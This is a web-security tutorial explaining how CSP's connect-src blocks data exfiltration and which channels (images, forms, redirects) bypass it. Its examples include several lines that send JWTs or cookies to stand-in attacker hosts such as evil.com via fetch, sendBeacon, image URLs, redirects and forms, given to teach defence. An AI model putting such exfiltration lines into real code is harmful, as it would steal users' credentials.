# Exfiltration Blocking: Locking Down `connect-src`

## 1. The Mental Model: The Outbound Phone Line

Most devs think of CSP as a wall keeping bad scripts *out*. **`connect-src` is the opposite**—it's a lock on the **outbound phone line** keeping your users' data *in*.

Imagine a burglar (a compromised npm package or a sneaky XSS payload) somehow slips past the front door and grabs your user's JWT from `localStorage`. Now they need to phone home to `evil-collector.com` with the stolen goods.

With a tight `connect-src`, the bouncer yanks the phone cord out of the wall:
*"Sorry pal, you can only call `api.myapp.com`. Dialing `evil-collector.com` is blocked."*

> **💡 Aha! #1: `connect-src` is your last line of defense against supply-chain attacks.**
> Even if a third-party npm package or analytics script turns evil *inside* your trusted bundle, a strict `connect-src` stops it from `fetch()`-ing credit cards or tokens to an attacker's server.

---

## 2. What `connect-src` Actually Controls

`connect-src` restricts the URLs that JavaScript and browser APIs can open **network connections** to:
- `fetch()`
- `XMLHttpRequest` (XHR)
- `WebSocket` (`ws://` and `wss://`)
- `EventSource` (Server-Sent Events)
- `navigator.sendBeacon()`
- `<a ping="...">`

```http
Content-Security-Policy:
  default-src 'self';
  connect-src 'self' https://api.myapp.com wss://ws.myapp.com;
```

```javascript
// ✅ Allowed: matches 'self' or explicit allowlist
await fetch('/api/profile');
await fetch('https://api.myapp.com/v1/orders');
const socket = new WebSocket('wss://ws.myapp.com/live');

// ❌ Blocked by browser! Throws TypeError: Failed to fetch
await fetch('https://evil-exfil.com/steal', {
  method: 'POST',
  body: JSON.stringify({ token: localStorage.getItem('jwt') })
});

// ❌ Blocked! sendBeacon is also governed by connect-src
navigator.sendBeacon('https://evil-exfil.com/log', document.cookie);
```

> **⚠️ Gotcha: `'self'` does NOT cover `wss://` or subdomains!**
> If your site is `https://app.myapp.com`:
> - `https://api.myapp.com` is **NOT** `'self'` (different subdomain).
> - `wss://app.myapp.com` is **NOT** `'self'` (different scheme: `wss:` vs `https:`).
> You must list them explicitly in `connect-src`.

---

## 3. The Sneaky Bypasses: What `connect-src` Does *Not* Block

`connect-src` is awesome, but it's **not** a silver bullet. If an attacker already has JS execution, they will try alternate exfiltration channels that `connect-src` doesn't govern:

1. **Image / CSS Leaks (`img-src` / `style-src`):**
   ```javascript
   // Bypasses connect-src! Governed by img-src instead.
   new Image().src = 'https://evil.com/leak?token=' + localStorage.jwt;
   ```
   **Fix:** Never leave `img-src *`. Lock `img-src` down to `'self' data: https://your-cdn.com`.

2. **Full-Page Redirects (`window.location`):**
   ```javascript
   // Bypasses connect-src! Navigation is not a fetch.
   window.location = 'https://evil.com/leak?token=' + localStorage.jwt;
   ```
   **Fix:** You can't stop `window.location` with `connect-src`—this is why preventing XSS (`script-src`) still comes first.

3. **Form Submissions (`form-action`):**
   ```html
   <!-- Bypasses connect-src! Governed by form-action. -->
   <form action="https://evil.com/steal" method="POST">
     <input type="hidden" name="secret" value="..." />
   </form>
   ```
   **Fix:** Always pair `connect-src` with `form-action 'self'`. (Remember: `form-action` does **not** fall back to `default-src`!)

> **💡 Aha! #2: CSP stops *automated* silent exfiltration.**
> A compromised script wants to steal data **silently** in the background (`fetch` / `sendBeacon`). Locking down `connect-src`, `img-src`, and `form-action` kills silent exfiltration—forcing any attacker to do a noisy full-page redirect that users immediately notice.

---

## 4. Practical Tips for Production

- **Be specific with paths? Carefule!** You *can* write `https://api.myapp.com/v1/`, **but** if your API has an open redirect, path-level CSP rules can be tricky. Usually origin-level (`https://api.myapp.com`) is the sweet spot.
- **Avoid `https:` (bare scheme) in `connect-src`.** Writing `connect-src 'self' https:` lets scripts talk to *any* HTTPS server on the internet—which completely defeats exfiltration blocking.
- **Watch out for `connect-src 'none'` on static pages.** If a marketing/docs page needs zero API calls, `connect-src 'none'` is rock-solid.

---

## 5. Quick Comparison Table

| Exfiltration Method | Blocked by `connect-src`? | What Actually Blocks It |
| :--- | :---: | :--- |
| `fetch()` / `XHR` | ✅ Yes | `connect-src` |
| `WebSocket` (`ws://` / `wss://`) | ✅ Yes | `connect-src` |
| `navigator.sendBeacon()` | ✅ Yes | `connect-src` |
| `EventSource` (SSE) | ✅ Yes | `connect-src` |
| `new Image().src = ...` | ❌ No | `img-src` |
| `<form action="...">` | ❌ No | `form-action` |
| `window.location = ...` | ❌ No | `script-src` (prevent XSS in the first place) |
